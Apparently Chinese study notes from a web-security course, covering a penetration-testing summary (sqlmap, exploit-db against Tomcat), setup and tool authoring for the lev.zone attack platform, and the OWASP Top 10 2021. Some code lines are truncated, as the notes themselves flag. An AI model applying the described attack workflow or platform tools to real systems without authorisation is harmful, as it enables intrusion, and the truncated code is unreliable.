- 漏洞发现：用 **sqlmap** 对 Web 页面检测，据运行结果判断存在 SQL 注入；
- 漏洞利用：用 **exploitdb** 查询 `Tomcat8.5.19` 的漏洞，下载利用脚本发起攻击。

> [!question] 思考题（原文）
> "你认为在渗透测试基础的四个部分中，**哪一部分最重要？**" —— 原文未附答复。
> 可结合本讲自答：**信息搜集**往往决定上限（原文也强调"信息搜集的好坏与多少将一定程度上导致这次渗透任务的结果优劣"）；但**目标确认**决定的是"打的是不是对的目标"（CDN 后面找错源站 = 全盘皆错）。从防御视角看，四步对应的是：**资产梳理 → 暴露面收敛 → 漏洞扫描 → 修复验证**。
> 精选留言 **love the way**（2022-04-05）：向老师要平台的邀请码。（原文未附作者答复；正文中给出的邀请码为 **`VefMiMj7N37tHDL7`**，仅支持有限个用户使用。）

### 36｜智能攻防：构建个性化攻防平台（p434）

> [!abstract] 本讲主线
> 上一讲"用"潮汐社区版，本讲"**建**"——一步一步学习如何**使用、添加工具、添加编排**，把个性化的攻防能力沉淀到平台上。潮汐开源社区版 **lev.zone** 具有三个功能：**工具/编排的使用、添加工具、添加编排**，**操作复杂度逐渐上升**。

#### 三个功能与准备工作的三部分（p434-p435）

| 功能 | 复杂度 |
| --- | --- |
| ① 对于**工具 / 编排的使用** | 最低 |
| ② **添加工具** | 中 |
| ③ **添加编排** | 最高 |

**注册**：首先需要注册账号，注册过程中需要一个邀请码，使用 **`VefMiMj7N37tHDL7`** 即可（**仅支持有限个用户使用**），这样就能登录成功。

**准备过程分三部分**：**前置环境安装 → 凭证上传与获取 → 本地运行**。

#### 一、使用工具 / 编排（p435-p437）

##### 环境安装：Docker（p435-p436）

- 安装地址：**`https://docs.docker.com/get-docker/`**，选择适合自己操作系统的 Docker 进行安装；
- **关键版本要求**：需要确保安装的 **Docker Engine 版本为 20.10.10 以上**；
- 如果直接点击页面上的默认安装是没有问题的；**但如果电脑中原本就有 Docker 工具**，可以在命令行输入 **`docker info`** 查看它的版本信息，**如果低于 20.10.10 版本，就需要重新下载**；
- 完成 Docker 安装后，**要确保每次使用潮汐社区版时，Docker 都处于启动状态**。

##### 凭证上传与获取（p436）

每一个使用潮汐开源社区的用户，**都需要将自己的设备与潮汐开源社区平台链接，以便工具包能够在本地运行**。

**步骤**：登录潮汐开源社区平台 → **账户设置 — 我的设备** → 选择**添加设备** → **生成随机 Token**。

> [!warning] 重要提醒（原文）
> "请注意，**此 Token 只会展示一次**，所以你最好把它记录在本地。"

##### SSH 配置（p436-p437，原文原样）

```bash
# 运行的命令
$ cd ~/.ssh
$ vim config
# 配置信息
Host lev
       HostName service.lev.zone
       Port 2222
       User example_name   #这里换成您潮汐开源社区的用户名
```

##### 本地运行（p437）

首先，在**账户设置 — 我的设备**中获取 **`docker-compose.yml`** 文件，然后进入 `docker-compose.yml` 所在文件目录，运行如下命令，**搭建本地数据库环境、容器调用环境及与潮汐开源社区平台系统的远程链接**；其中这里的 **Token 即为凭证获取时记录在本地的内容**：

```bash
LEV_USER=example_name LEV_TOKEN=“lev-token” docker compose up -d
# 将example_name改为你的用户名，lev-token改为你的token内容。
```

等待一段时间，**使得容器全部启动完毕**，到这里就可以在潮汐开源社区任意使用各种安全工具了。

#### 二、添加工具（p437-p452）

> [!note] 前置条件
> 添加工具的学习**需要你完成了使用工具 / 编排的相关配置**，除此之外还需要进行一些**额外的配置**。

##### 额外配置 1：Python 与 PDM 环境（p437-p440）

**原因**：编写及上传个人工具与编排到潮汐开源社区的**主要语言为 Python3.10 及以上的版本**，所以需要安装相应的 Python 环境。

| 项目 | 说明 |
| --- | --- |
| Python | 下载方式：访问 **`https://www.python.org/downloads/`**，选择符合电脑操作系统的 Python3 最新版本 |
| **PDM** | 潮汐开源社区会利用 **PDM** 进行一些**包的管理、工具的可用性测试以及工具的上传**。下载方式：进入 PDM 官网 **`https://pdm.fming.dev/`**，点击 **Installtion** 选项查看命令行安装方式 |

**PDM 安装命令（原文原样）**：

```bash
# Linux/Mac
curl -sSL https://raw.githubusercontent.com/pdm-project/pdm/main/install-pdm.py
# Windows
(Invoke-WebRequest -Uri https://raw.githubusercontent.com/pdm-project/pdm/main/
```

**加入系统路径（原文原样）**：

```bash
export PATH=/root/.local/bin:$PATH
```

**安装检查**：完成这一步骤后，可以输入 **`pdm -V`** 进行检查，如果看到输出的版本信息就代表安装成功了。

**pep582 环境变量配置（原文原样，不同 shell 各不同）**：

```bash
# Bash
pdm --pep582 >> ~/.bash_profile
pdm completion bash > /etc/bash_completion.d/pdm.bash-completion
pdm config feature.install_cache on
# Zsh
pdm --pep582 >> ~/.zprofile
pdm config feature.install_cache on
# Oh-My-Zsh:
pdm --pep582 >> ~/.zprofile
mkdir $ZSH_CUSTOM/plugins/pdm
pdm completion zsh > $ZSH_CUSTOM/plugins/pdm/_pdm
# Then make sure pdm plugin is enabled in ~/.zshrc
pdm config feature.install_cache on
#Fish
pdm --pep582 >> ~/.fprofile
pdm completion fish > ~/.config/fish/completions/pdm.fish
pdm config feature.install_cache on
# Powershell
# Create a directory to store completion scripts
pdm --pep582
mkdir $PROFILE\..\Completions
echo @'
Get-ChildItem "$PROFILE\..\Completions\" | ForEach-Object {
   . $_.FullName
}
'@ | Out-File -Append -Encoding utf8 $PROFILE
# Generate script
Set-ExecutionPolicy Unrestricted -Scope CurrentUser
pdm completion powershell | Out-File -Encoding utf8 $PROFILE\..\Completions\pdm
pdm config feature.install cache on
```

> [!warning] 原文笔误 / 不一致标注（3 处）
> ① PDM 官网的菜单名写作 **"Installtion"**，正确应为 **Installation**；
> ② Powershell 段最后一行是 **`pdm config feature.install cache on`**（`install` 与 `cache` 之间是空格），而 Bash/Zsh/Fish 段均为 **`feature.install_cache`**（下划线）——**两处不一致**，按原文保留；
> ③ Fish 段写入 `~/.fprofile`，而 Fish 的配置文件通常为 `~/.config/fish/config.fish`，**原文写法存疑**，按原文保留。

**VSCode 编译器设置（原文原样）**：需要用 VSCode 编译器，点击左下角的设置按键，然后搜索 settings，点击 **Edit in settings.json**，将如下命令加入：

```json
{
 "python.autoComplete.extraPaths": ["__pypackages__/<major.minor>/lib"],
 "python.analysis.extraPaths": ["__pypackages__/<major.minor>/lib"]
}
```

##### 额外配置 2：SSH 公钥与 SDK 凭证（p440-p441）

**检查是否已有 SSH 密钥对（原文原样）**：

```bash
Linux:
cd ~/.ssh
ls -la
# 如果有 .pub 文件存在（如 id_rsa.pub），则不需要再生成 SSH 公钥
cat ~/.ssh/id_rsa.pub
Windows:
cd C:\Users\username\.ssh    #username 是当前 Windows 用户名称
dir
# 如果有 .pub 文件存在（如 id_rsa.pub），则不需要再生成 SSH 公钥
type C:\Users\username\.ssh\id_rsa.pub
```

**生成密钥对（原文原样）**：

```bash
Linux:
ssh-keygen -t ecdsa -C "youremail@example.com"
# 不建议利用 rsa 加密算法生成密钥对，ecdsa 安全性更高
Windows:
安装 git: https://git-scm.com/download/win
进入 git bash
ssh-keygen
# 不建议利用 rsa 加密算法生成密钥对，ecdsa 安全性更高
```

> [!tip] 与安全密码学章节的呼应
> "**不建议利用 rsa 加密算法生成密钥对，ecdsa 安全性更高**" —— 可与第 06 讲（RSA 低加密指数攻击）、第 09 讲（现代密码学 RSA/DSA/**ECC**）对照复习：ECC/ECDSA 在同等安全强度下密钥更短，是现代默认选择。

**上传与获取**：
- 生成密钥对后，在**账户设置 — 公钥管理**中，选择**上传 SSH 公钥**，将上述步骤生成的 **`.pub` 公钥文件内容**复制粘贴进行添加；
- 除此之外，还需要获取 **SDK 凭证**，它会在**上传工具包时**进行运用：在**账户设置 — 开发者设置**中，选择**生成 Token**，并将它记录在本地。

##### 镜像管理（p441-p445）

**镜像的作用（原文）**：在潮汐社区版中的**工具都是放在镜像中的**，然后**系统调用上传的 py 文件，对这个镜像进行执行函数的设置从而运行这个工具**。

**Dockerfile 示例（原文原样）**：

```dockerfile
FROM python
RUN pip install requests
RUN pip install bs4
RUN pip install argparse
RUN pip install lxml
COPY dsuc.py .
```

**解读**：`FROM` 语句是**从 Dockerhub 中引入镜像源 Python**，在这个镜像源中**已经安装好了 Python3 环境**，只需在此基础上继续构建，**安装一些 Python 包，并将相同目录下的工具文件 `dsuc.py` 拷贝进镜像中**就完成了工具的构建。

**构建命令（原文原样）**：

```bash
docker build . -t lev:latest
```

**完整流程（5 步）**：

| 步骤 | 内容 |
| --- | --- |
| 1 | 作为开发者用户，**首先需要在自己的 GitHub 账号下创建一个仓库**用于构建自己的某个工具 |
| 2 | 将 **Dockerfile 以及依赖的文件 `dsuc.py` 一起上传到 GitHub** 上 |
| 3 | 在潮汐开源社区平台的**账户设置 — 开发者设置**中，选择**绑定 GitHub 账户**，并**授权潮汐开源社区对我们 GitHub 仓库的访问** |
| 4 | 在平台的**仓库 — 镜像管理**中，选择**添加镜像**，将名称填写为需要上传或测试的工具名以及适当的描述信息，点击提交 → **平台会对提交的镜像进行审核**，通过之后该工具镜像就可供使用 |
| 5 | 完成镜像的添加后，**对镜像的构建规则进行设置**：在镜像管理中点击上传的镜像 → 选择**构建规则** → 点击**添加规则** → 之后**根据 GitHub 中的类型，选择构建类型**等信息 → 点击提交，即可完成镜像配置规则的设置 |

**构建**：完成构建规则的设置后，点击**构建**，生成镜像；等待一段时间后，可以在**构建结果**观察到构建信息。这样工具镜像就可以使用了。

##### 添加工具 / 编排：工作区与目录结构（p445-p446）

**创建工作区并初始化（原文原样）**：

```bash
# 添加官方插件 pdm_lev
pdm plugin add pdm_lev
# 配置接入潮汐的 SDK 的凭证 将之前获取的 token 设置为全局变量
export LEVHUB_KEY={SDK token}
# 其中 username 代表你的用户名，tool 代表将要上传的工具名
pdm lev new username.tool   
# 在 ./lev-hub/username.tool 目录下安装 levrt 包
cd ./lev-hub/username.tool
pdm config pypi.url https://pypi.tuna.tsinghua.edu.cn/simple
pdm add levrt
```

**生成的目录结构（原文原样；以用户名 `example`、工具名 `test` 为例）**：

```text
example.test
├── lev
│   └── example
│       └── test
│           ├── __init__.py
│           ├── __pycache__
│           │   ├── __init__.cpython-310.pyc
│           │   ├── asset.cpython-310.pyc
│           │   └── tool.cpython-310.pyc
│           ├── asset.py
│           └── tool.py
└── pyproject.toml
```

**改名说明（原文）**：文件 **`tool.py` 代表我们调用工具的方式**，我们需要**将它的名称改为实际的软件名 `test.py`**，**同时注意将 `asset.py`、`test.py` 以及 `_init_.py` 中的 `tool` 修改为 `test`**。

> [!warning] 原文笔误标注
> 此处写作 **`_init_.py`**，实际应为 **`__init__.py`**（目录结构中已正确显示为 `__init__.py`）。按原文保留并标注。

##### 工具代码：多模式工具（p447-p448，原文原样）

```python
"""
test工具的描述
# 此处需要空一行
---
name: test # 工具名称 
category:
 # 工具的分类，根据开发文档最下方的类型进行选择。
   - recon 
"""
# 工具的模式。
__modes__ = ["fast", "slow"]
# 导入工具依赖包，分别用于启动工具镜像、将结果数据写入数据库和改写 ENTRYPOINT
from levrt import Cr, ctx, remote
# url 是一个需要输入的字符参数。
def fast(url:str) -> Cr:
   """
   test fast模式
   ```
   await test.fast(["talentsec.cn"])
   ```
   ---
   params:
     domain:
       desc: 进行检测的域名
       patterns:
          - talentsec.cn
   image: .example.test:v1
   model: example/test.fast:1.0
   """
   @remote
   def entry(url):
       import subprocess
       import json
       output = subprocess.check_output(["python3", "/dsuc.py", "-u", url],tex
       outpuy = output.split("\n")
       outpuy.pop()
       result =  {"result":output}
       ctx.update(result)
   return Cr(".zerone.test.fast:v1", "zerone/test.fast:1.0", entry=entry(url))
```

```python
def slow(url:str) -> Cr:
   """
   test slow模式
   ```
   await test.slow(["talentsec.cn"])
   ```
   ---
   params:
     domain:
       desc: 进行检测的域名
       patterns:
          - talentsec.cn
   image: .example.test:v1
   model: example/test.slow:1.0
   """
   @remote
   def entry(url):
       import subprocess
       import json
       output = subprocess.check_output(["python3", "/dsuc.py", "-u", url, "-s
       output = output.split("\n")
       output.pop()
       result =  {"result":output}
       ctx.update(result)
   return Cr(".example.test.slow:v1", "zerone/test.slow:1.0", entry=entry(url)
```

> [!warning] 原文多处笔误 / 截断（必须标注）
> ① `fast` 模式的 `entry` 中 **`outpuy`**（应为 `output`）拼写错误，且最后 `result = {"result":output}` 用的又是 **`output`** —— 与 `slow` 模式写法不一致，属原文笔误；
> ② `fast` 模式返回的镜像名写作 **`.zerone.test.fast:v1` / `zerone/test.fast:1.0`**，而注释中的 `image`/`model` 及其他位置一律为 **`example`** —— **`zerone` 疑为笔误**；
> ③ 两处 `subprocess.check_output(...)` 的最后一个参数（`text=True`）**均被 PDF 换行截断**；
> ④ `slow` 模式末尾 `entry=entry(url)` **缺少右括号**，属排版截断。
> 以上均按原文原样保留，不做补全。

##### 工具代码：无模式工具（p448-p449，原文原样）

```python
from levrt import Cr, ctx, remote
def test(url:str) -> Cr:
   """
   test工具的描述
   ```
   await test("talentsec.cn")
   ```
   ---
   name: test url查询工具
   params:
     domain:
       desc: 进行检测的域名
       patterns:
          - talentsec.cn
   category:
     - misc
   image: .example.test:v1
   model: example/test:1.0
   """
   @remote
   def entry(url):
       import subprocess
       output = subprocess.check_output(
               ["python3", "/dsuc.py", "-u", url], text=True)
       output = output.split("\n")
       output.pop()
       result =  {"result":output}
       ctx.update(result)
   return Cr(".example.test:v1", "example/test:1.0", entry=entry(url))
```

##### 编排代码：`asset.py`（p449-p451，原文原样）

```python
# test（多模式工具简单调用）
import asyncio as aio
from levrt import ctx
from . import test
async def slow_test(domain:str):
   """
   编排描述。
   ```
   await slow_test(“talentsec.cn”)
   ```
   —
   name: slow test 检测
   params:
     domain:
       desc: 进行检测的域名
       patterns: 
           - talentsec.cn
   model: example/test.slow:1.0
   """
   result = await test.slow(domain)
   data = await result.get()
   print(data)
async def fast_test(domain:str):
   """
   编排描述
   ```
   await fast_test(“talentsec.cn”)
   ```
   —
   name: fast test 检测
   params:
     domain:
       desc: 进行检测的域名
       patterns:
           - talentsec.cn
   model: example/test.fast:1.0
   """
   result = await test.fast(domain)
   data = await result.get()
   print(data)
```

```python
# test（无模式工具简单调用）
import asyncio as aio
from levrt import ctx
from .test import test
async def simple_test(domain:str):
   """
   攻击者利用一个泛用于Unix系统中的二进制文件，使他们能够提升他们的权限并执行他们不应该被授权执
   在此攻击模式下，gtfobins工具将利用输入的Unix二进制文件名，搜寻它可能存在的权限提升命令。
   ```
   await simple_test(“talentsec.cn”)
   ```
   —
   name: simple test 检测
   params:
     domain:
       desc: 进行检测的域名
       patterns:
           - talentsec.cn
   model: example/test:1.0
   """
   result = await test(domain)
   data = await result.get()
```

> [!warning] 原文残留文本标注
> 无模式 `simple_test` 的文档字符串中出现了**与 gtfobins（Unix 二进制提权）相关的描述文字**，明显是**从另一个工具模板复制过来的残留**，与 `test` 工具（URL 查询）无关。按原文保留，复习时忽略该段。

##### 模块导出：`__init__.py`（p451，原文原样）

```python
# test 多模式工具
__all__ = [“test”, "slow_test", "fast_test"]
# 设定上传到潮汐社区的导出数组
from . import test # 工具定义的所有模式导入
from .asset import slow_test, fast_test # 导入编排
# gtfobins（无模式工具模块导出）
__all__ = ["test", "simple_test"]
from .test import test
from .asset import simple_test
```

##### 本地测试：`main.py`（p451-p452，原文原样）

```python
# 以多模式 test 工具为例
from lev.example.test import fast_test
if __name__ == "__main__":
   import levrt
   # import logging
   # logger = logging.getLogger("lev")
   # logger.setLevel(logging.DEBUG)
   # logger 相关的命令可以使工具在执行时，编译器命令行输出调试数据
   levrt.run(fast_test("talentsec.cn"))
   #注意，为了 subprocess 正确的执行命令，传入编排的参数值都要符合参数定义的类型
```

**启动 talentsec/lev 容器（原文原样）**：

```bash
docker run -v /var/run/docker.sock:/var/run/docker.sock --rm -it talentsec/lev
# 或者可以使用如下环境变量传入 LEV_USER 及 LEV_AGENT_KEY 的方式
docker run -e LEV_USER=<your username> -e LEV_AGENT_KEY=<agent key> -v /var/run
# 配置关联潮汐系统的终端 VPN 实例凭证 lev-agent-key
```

**测试与上传**：

| 步骤 | 命令 / 位置 |
| --- | --- |
| 等待容器启动完成后，进行测试 | 在目录 `./lev-hub/username.tool` 下用 **`pdm run python main.py`** 进行工具 / 编排的测试，有问题及时修改 |
| 修改好并检测没问题后，添加工具 / 编排 | 在 `./lev-hub/username.tool` 目录下，运行 **`pdm lev upload`** |

这样，就完成了一个工具 / 编排的添加。

#### 总结与思考题（p452-p453）

- 使用潮汐社区版构建自己的**个性化攻防平台**：注册登录 → 配置 → 按需求选择"只用工具"还是"自己添加工具"；
- **只想使用其中的工具**：只需做好**环境准备**，包括 **Docker 的安装、凭证的上传与获取**，可参考文档中的使用说明；
- **想自己添加工具**：还需参考**开发文档**，完成**环境的安装**，学习**上传工具及编排**以及**本地测试**的方法；
- 原文鼓励："你可能在第一次上传工具或编排时感到困难，不要灰心，只要成功过一次后，后续我们就可以轻松分享自己的工具，并且收获其他用户的感激与认可！"

> [!question] 思考题（原文）
> "你对潮汐社区版有什么建议？" —— 原文未附答复。
> 精选留言 **几叶星辰**（2022-03-18）："感觉有点推荐社区的意思" —— **原文未附作者答复**。

## 附录｜导读：解读 OWASP Top 10 2021（p454-p462）

> [!abstract] 附录说明
> 本篇在 PDF 中位于全书末尾（p454-p462），但内容上是**全书的导言与总纲**。本笔记按**原书页码顺序**放在此处，并在目录概览中对应标注。它回答三个问题：**OWASP 是什么、2021 版相对 2017 版变了什么、如何把 OWASP Top 10 落地到一个安全项目**。

### OWASP 与 OWASP Top 10 的定位（p454-p455）

| 维度 | 内容 |
| --- | --- |
| **OWASP** | 致力于**帮助企业和机构开发、购买和维护安全可信的应用和 API**；是一个**非营利性的公益组织**；所有与之相关的产品（**工具、文档、视频和 PPT**）都是**免费开放给所有人**的 |
| **OWASP Top 10** | 该组织创立的一个**认知型的文档清单**，帮助我们在目前的技术趋势下了解 **Web 业务系统中最常见、最高危的十类安全风险和漏洞** |
| 如何正确使用 | 安全业内有许多人将它作为一种 **coding 或测试的标准**，但也因为它**只包含了最具影响力的十类安全风险**，所以在这些方面其实**并不详实**；但它依旧可以作为一个**好的起点** |

> [!tip] 与本书结构的关系
> 本笔记 36 讲基本就是按 **OWASP Top 10 2021** 的条目展开的：A01 失效的访问控制（讲 01-05）、A02 加密失败（讲 06-11）、A03 注入（讲 12-24）、A04 不安全的设计（讲 25-27）、A05 安全误配置（讲 28-30）、A06 易受攻击和过时的组件（讲 31）、A08 软件和数据完整性故障（讲 32）、A10 SSRF（讲 33）。

### 2021 版相对 2017 版的变化（p455-p456）

**排名下降的两类**：

| # | 变化 | 下降原因（两条） |
| --- | --- | --- |
| 1 | 曾经的安全风险之王"**注入**"已经从**排位第一下滑到第三** | ① **目前整个行业安全意识的提高**，大大降低了线上运营中业务系统存在高危安全风险的可能性——大部分公司在 Web 业务系统上线之前都会经过详细的渗透测试，而这个流程在几年之前还没有这么普遍；② **第三方安全和认证组件的成熟**，降低了认证失败的安全风险 |
| 2 | **认证失败**诱发的安全风险从**第二下降到了第七** | 同上 |

**排名上升的五类（必背）**：

| # | 变化 |
| --- | --- |
| 1 | **敏感信息泄露**以新的风险形式——**加密失败**出现，上升到**第二位** |
| 2 | **失效的访问控制**上升到**第一位** |
| 3 | **安全误配置**从第六位微弱上升到**第五位** |
| 4 | **存在安全缺陷的以及过时的组件**从第九位上升到**第六位** |
| 5 | **日志记录及监控不足**从第十位上升到**第九位** |

**上升幅度较大的三类，及其共性（原文重点分析）**：**加密失败、失效的访问控制、存在安全缺陷的组件**。

- **加密失败及失效的访问控制的共性**：都是**非代码层技术性漏洞**，无论是使用了不当的编码加密，还是业务逻辑分割不严密，都是**传统安全领域扫描器难以发现的风险种类**；
- **存在缺陷的安全组件**：是在目前**技术多元化趋势**下，一个**必然出现**的安全风险种类。

> [!tip] 这条"共性"解释了很多事
> 它正好解释了本书为什么花大量篇幅讲**业务逻辑漏洞（讲 25）**、**信息泄露（讲 26）**、**账户体系（讲 27）**——这些都是**扫描器找不到**的类别，也正是人工测试的价值所在。

**新增的三类风险**：

| # | 新增风险 | 说明 |
| --- | --- | --- |
| 1 | **不安全的设计** | 与上升的安全风险原因相似，**随着自动化安全检测技术的提高，业务系统在设计中自身存在的问题开始更多地成为热点风险** |
| 2 | **软件及数据完整性故障** | 反映了一类成长非常迅速的新形态威胁——**供应链污染**：**从上游组件开始污染，最终影响到终端客户**的攻击，近些年取得了很大程度的发展 |
| 3 | **服务端请求伪造（SSRF）** | 新进入 TOP 10 |

### 十项安全风险逐条解读（p456-p458）

| 编号 | 名称 | 原文要点 |
| --- | --- | --- |
| **A01:2021** | **失效的访问控制** | 访问控制存在的意义是**设定了一种边界**，使得用户不能获得在边界之外进行操作的权限。当访问控制失效，**通常会导致非授权信息的泄露、越权修改及破坏数据、执行权限外的操作**等后果 |
| **A02:2021** | **加密失败** | 这项风险在 2017 年清单中以"**敏感信息泄露**"的形式存在，它更多的是一种**常见的风险信号，而不是直接导致安全事件发生的根源**。因此更多的关注点应该放在**密码学的失败调用**这些方面；在实际工作场景下，这类失败的调用往往会**伴随着数据泄露事件一起发生** |
| **A03:2021** | **注入** | 2017 年清单中**高居榜首**。通常以 SQL、NoSQL、命令注入等形式存在。随着**自动化检测技术**的发展，企业和机构往往**在开发过程中就引入一系列安全工具**来增强安全属性，比如在 **CI/CD 中引入 SAST 以及 DAST 工具**，这就大大降低了出现这类风险的概率——**这也是这两年大热的 DevSecOps 的理念** |
| **A04:2021** | **不安全的设计** | 2021 年**新引入**。主要关注**设计和业务流程上的风险**，是一个比较宽泛的话题。这里指的是**在产品设计过程中，通过安全规范的设计以及威胁建模等流程，那些能被我们检测和规避的安全威胁种类** |
| **A05:2021** | **安全误配置** | 从第六名上升到第五名。变化虽小但"**一叶知秋**"——**随着技术架构向高度"可配置化"软件的迁移**，这种风险类别的排位上升并不令人惊讶 |
| **A06:2021** | **易受攻击和过时的组件** | 随着技术蓬勃发展，大部分产品都会**不同程度地依赖各种第三方组件**；随着系统复杂度提升和规模扩大，也会出现**组件更新不及时**的情况。这些风险可能涉及的资产包括 **OS、Web 中间件、DBMS、API、库**等——"从这个角度你就可以发现随着企业规模的扩大，在攻击者眼中的攻击点有多么广泛" |
| **A07:2021** | **识别和认证失败** | **确认用户的身份、认证过程以及 Session 管理**是预防认证相关风险的关键点。这一风险类别可能面临的攻击包括**暴力破解、密码喷洒、弱口令、Session 管理不当**等诸多问题 |
| **A08:2021** | **软件和数据完整性故障** | 主要关注**软件更新、关键数据以及"CI/CD"流水线的完整性校验**。直白地说：现在大多数应用都不同程度依赖于**外部的插件、库、模块以及第三方源**，所有这些外部风险**都可以通过一次不安全的"CI/CD"流水线直接引入到应用中**；更进一步，**应用的自动更新策略已经广泛普及，但是关于更新内容的完整性检测却没有跟上**，这就导致软件更新可能直接引入安全风险 |
| **A09:2021** | **安全日志记录及监控失败** | 主要目的是**提供更多信息，并且帮助我们去发现、评估及响应出现的入侵事件**。为达到这个目的，**完善的安全日志记录以及持续的监控服务**就显得尤为重要。需要考虑：如何记录不同的事件及 API 活动记录、管理日志文件该如何**存储和维护** |
| **A10:2021** | **服务端请求伪造** | 现代 Web 应用普遍为终端用户提供了更多便捷的功能，其中包括**获取一个目标的 URL 资源**的功能，也正因如此 SSRF 成为一种**快速攀升**的威胁种类。一旦这类风险发生，尽管这些内网系统**可能被保护在防火墙或者 VPN 之后，却很有可能会威胁到 Web 业务系统后端的内网系统** |

> [!info] 建议复习原书图表：第 462 页 - 图「OWASP Top 10 2021 十项风险总结」
> 核心结论：A01/A02 两大"非代码层技术性漏洞"占据前两位，标志着 Web 安全的主战场从"语法层"转向"**设计与配置层**"。

> [!warning] 原文笔误标注
> A03 条目中写作"**NoSQLayer**"，应为 **NoSQL**（疑为排版错误）。按原文保留并标注。

### 如何将 OWASP Top 10 应用到一个安全项目（p458-p460，六步必背）

> [!note] 前提认知
> "虽然 OWASP TOP 10 的设计初衷**并非一个安全项目的检查清单**，但是这并不妨碍它成为一个**好的安全基线**。"

| 步骤 | 要点 |
| --- | --- |
| **第一步：认清安全项目的差距和目标** | 在启动安全项目前，**评估当前我们所处的位置**，准确识别在**管理、设计、实现、验证**这些过程中，哪些是**立即需要去解决的问题**而非可以等待的问题。具有丰富经验的 CSO 们都有的深刻认知：**安全建设是个无底洞，攻防一直是道高一尺魔高一丈的循环**。因此在企业发展过程中，**如何准确地评估当前安全事务的优先级，并且利用有效资源进行针对性的防御，才是衡量安全技术水平的试剑石** |
| **第二步：为安全开发生命周期做好计划** | "**安全开发生命周期**"被业内认为是最简单也是最有效的安全方案，可以在安全团队与开发团队之间**构建紧密的合作关系**。这项计划目的是可以**持续地提高、检测、以及替换不安全的组件**。虽然构建之初看起来需要大量投入，但它却可以使我们**快速启动一个原型，然后随着开发节奏的推进不断集成新的安全工具**。**在产品或者项目落地之初就引入安全建设方案，往往是最佳选择**——正所谓"好的开始是成功的一半"：一方面可以**培养开发团队的良好编码习惯**，另一方面可以**在不断迭代中强化安全能力，不会在某一个阶段突然出现大笔的安全开销** |
| **第三步：与开发团队一起实现安全开发过程** | 需要**在开发前期获得开发团队的认可，过程中确保他们持续性的参与，开发过程之后让他们更安全快速地交付更多应用**。期待的安全开发过程应该是**覆盖整个企业以及应用安全生态**的，而非像过去一样采用**单点或者单应用模式**。注意：**应该将安全能力融入到开发过程当中，而非作为单一测试过程独立存在** |
| **第四步：将过去和未来的应用迁移到当前的安全开发过程中** | 当新的安全检测能力集成到安全开发过程后，应该**通过持续集成（CI）来检测历史代码中是否存在不安全的使用**，并通过**警告或者拒绝构建**的方式督促改进。这样不仅可以有效防止安全隐患悄悄潜入应用中，也可以减轻未来的安全成本。**最佳实践**：还应该**为警告或者拒绝构建的原因增加一项链接**，使开发人员可以快速找到安全合理的解决方案 |
| **第五步：确保安全开发过程已经集成了 OWASP Top 10** | 从最重点的安全问题着手，例如：① **自动检测以及修复有安全隐患的组件**；② **自动检测代码是否存在注入隐患或者推荐一个更加安全高效的 lib 来预防注入问题的发生**。随着更多安全组件的引入，可以更高效且安全地开发应用；而**安全团队的一项重要任务就是保证这些安全组件的持续更新和有效性** |
| **第六步：构建一个成熟的安全检测体系** | 想要构建成熟的安全检测体系**不能仅仅止步于 Top 10**。**安全的有效性往往取决于安全建设的最短板**。要做的首先是**从 OWASP Top 10 入手，将主流安全风险降到最低**，然后**开枝散叶引入更丰富的安全体系**（包括 Top 10 不包含的安全风险，以及更丰富的自动化检测手段，如 **DAST** 等），这样才能构建成熟的安全检测框架 |

> [!tip] "第六步"是全书的收尾呼应
> 讲 34 的 Crawler + Fuzzing 正是这里说的"更丰富的自动化检测手段，如 DAST"；讲 35-36 的潮汐社区版则对应"安全组件的持续更新和有效性"。

#### 总结与思考题（p461-p462）

- OWASP Top 10 2021 是安全领域的"**风向标**"；
- 与 2017 版对比：**加密失败、失效的访问控制和存在安全缺陷的组件**是需要重点关注的安全风险；
- 落地六步：**找好定位排优先级 → 制定安全开发生命周期 → 与开发团队打配合 → 迁移历史与未来应用 → 集成 Top 10 → 逐步完善安全检测体系**。

> [!question] 思考题（原文）
> "这节课我们一直在探讨 TOP 10，那么你能否找到一些**未被列入 TOP 10 的安全风险种类**呢？"
> → 精选留言（**这是本书少见的带作者回复的留言，含金量高**）：
> - **DoHer4S**（2021-12-20）：**CSRF / XSS / HTTP HEADER ATTACK** 等～ → **作者回复**："超棒哦，一看就是懂行的童鞋！"
> - **sugar**（2021-12-15）：经典漏洞 **clickjacking（点击劫持）**，在当年道哥的《白帽子讲 Web 安全》里就提到过 → **作者回复**："棒棒的！正在考虑加餐部分要不要讲讲这个 part！"
> - **Geek_su**（2021-12-31）：**社会工程学诱骗** → **作者回复**："hhh 现在很多 HW 或者攻防演练活动的主要使用手法之一"
> - **meta-algorithmX**（2021-12-16）：**DDoS、CC 攻击**算么？ → **作者回复**："当然算呀，在后续内容里有相关实操哦"
> - **e**（2021-12-19）：老师，**文件上传漏洞算 A01 吗**，不算的话算第几？ → **作者回复**："从技术角度分析部分算是吧，但是**从漏洞利用角度又可以独立为一类**，正在考虑加餐部分要不要搞一发这个专题"
> - **庄风**（2021-12-30）：前几天的 **Log4J 事件**，应该属于"A06：易受攻击和过时的组件"吧 → **作者回复**："严格意义上呢，算一部分，因为 log4j 也不过时，hhh。**如果你使用了老版本 log4j 但是就是不更新，那就算！**"
> - **韩晔**（2022-02-08）：log4j 使用低版本，虽然属于过时的组件但是没有漏洞，存在什么潜在风险呢。→ **原文未附作者答复**
> - **几叶星辰**（2022-02-15）：威胁建模，安全设计会讲吗 → **原文未附作者答复**
> - **待时而发**（2021-12-16）：不安全的加密存储是不是也属于"不安全的设计"？例如连接数据库后没有清理掉内存中的数据库连接信息 → **作者回复**："这个要看具体实现了哟，如果后续连接不再依赖数据库认证信息，**清理掉内存的相关信息有助于抵御内存拷贝攻击**哦"

## 复习检查清单

> [!tip] 使用方法
> 以下 18 条自测题按**篇**组织，覆盖全部 36 讲 + 附录。建议**遮住答案口述**，能完整复述要点即算通过；答不上来的条目直接跳回对应小节。

### 第一篇 访问控制与权限边界（讲 01-05）

1. **失效的访问控制有哪些典型场景？** 能否说出 7 类，并解释 CVE-2010-1637（SquirrelMail `mail_fetch`）中 `$A \land B \land (C \lor D)$ 这个漏洞模型是怎么建模的？5 条访问控制设计原则分别是什么？
2. **路径穿越的成因与 4 类场景是什么？** CVE-2009-4194（Golden FTP Server 4.30）为什么能删到 `../test.txt`？"编码 / 架构 / 防御"三阶段防御分别做什么？
3. **敏感数据泄露的 4 类风险场景是什么？** ERP 案例中 Burp 爆破的号段与耗时是多少？为什么原文说这类问题需要 BAS / SAST / 威胁建模？
